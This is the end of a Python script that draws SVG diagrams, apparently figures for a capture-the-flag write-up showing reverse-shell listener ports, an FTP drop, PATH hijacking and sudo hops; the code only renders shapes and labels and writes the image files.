        b.append(M(774, y + 41, sub, 9.5, MUTE))
        cy_ = y + 27
        if dead:
            b.append(C(262, cy_, 8, '#0b0a1f', DIM, 2)); b.append(C(738, cy_, 8, '#0b0a1f', DIM, 2))
            b.append(L(280, cy_, 470, cy_, DIM, 3, '4 6', 0.8))
            b.append(L(530, cy_, 720, cy_, DIM, 3, '4 6', 0.8))
            b.append(L(490, cy_ - 9, 510, cy_ + 9, MAG, 3)); b.append(L(510, cy_ - 9, 490, cy_ + 9, MAG, 3))
            b.append(M(500, cy_ + 26, via, 10.5, MUTE, 'normal', 'middle'))
            continue
        if left == 'no listener':
            b.append(C(738, cy_, 8, col, None))
            b.append(L(270, cy_, 725, cy_, col, 3.4, '8 6', 1, '')); b.append(C(262, cy_, 8, '#0b0a1f', DIM, 2))
            b.append(M(500, cy_ - 8, via, 10.8, col, 'bold', 'middle'))
            continue
        b.append(C(262, cy_, 8, col)); b.append(C(738, cy_, 8, col))
        b.append(P('M 270,%d C 420,%d 580,%d 730,%d' % (cy_, cy_ + 30, cy_ + 30, cy_), 'none', col, 3.6, 1, 'stroke-dasharray="9 6"', flow('1.6s')))
        b.append(M(500, cy_ + 12, via, 10.8, col, 'bold', 'middle'))
    b.append(M(40, 674, 'the second row for 6666 is the same account again: the first reverse shell kept the healthcheck loop busy, so it needed a fresh connection', 11, MUTE))
    return svg(W, H, '\n'.join(b), 'A patch panel with listener ports on the left joined by coloured cables to the shells of each account on the right')


if __name__ == '__main__':
    for name, fn in (('banner.svg', banner), ('handoff-rows.svg', handoff), ('ftp-drop.svg', ftp_drop),
                     ('path-hijack.svg', path_hijack), ('sudo-hops.svg', sudo_hops), ('patch-panel.svg', patch_panel)):
        with open(os.path.join(HERE, name), 'w', encoding='utf-8') as f:
            f.write(fn())
        print('wrote', name)
